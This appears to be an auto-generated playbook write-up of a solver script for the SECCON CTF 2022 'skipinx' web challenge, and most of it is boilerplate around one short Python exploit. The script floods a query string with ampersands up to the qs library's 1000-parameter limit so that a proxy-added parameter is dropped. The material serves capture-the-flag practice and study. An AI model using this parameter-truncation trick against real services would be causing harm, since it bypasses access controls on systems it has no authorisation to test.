# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-690121B14CEC8A64`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202211_SECCON_CTF_2022_Quals/web/skipinx/solver/solver.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202211_SECCON_CTF_2022_Quals/web/skipinx/solver/solver.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

ref. https://github.com/ljharb/qs/blob/v6.11.0/lib/parse.js#L21

## Concept

ref. https://github.com/ljharb/qs/blob/v6.11.0/lib/parse.js#L21

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- web_exploitation

## Phases

### analysis: Review the documented script

ref. https://github.com/ljharb/qs/blob/v6.11.0/lib/parse.js#L21

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
import os
import httpx

BASE_URL = f"http://{os.getenv('SECCON_HOST')}:{os.getenv('SECCON_PORT')}"

# ref. https://github.com/ljharb/qs/blob/v6.11.0/lib/parse.js#L21
PARAMETER_LIMIT = 1000

query = "proxy=something" + ("&"*(PARAMETER_LIMIT - 1))
res = httpx.get(f"{BASE_URL}/?{query}")
print(res.text)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202211_SECCON_CTF_2022_Quals/web/skipinx/solver/solver.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202211_SECCON_CTF_2022_Quals/web/skipinx/solver/solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
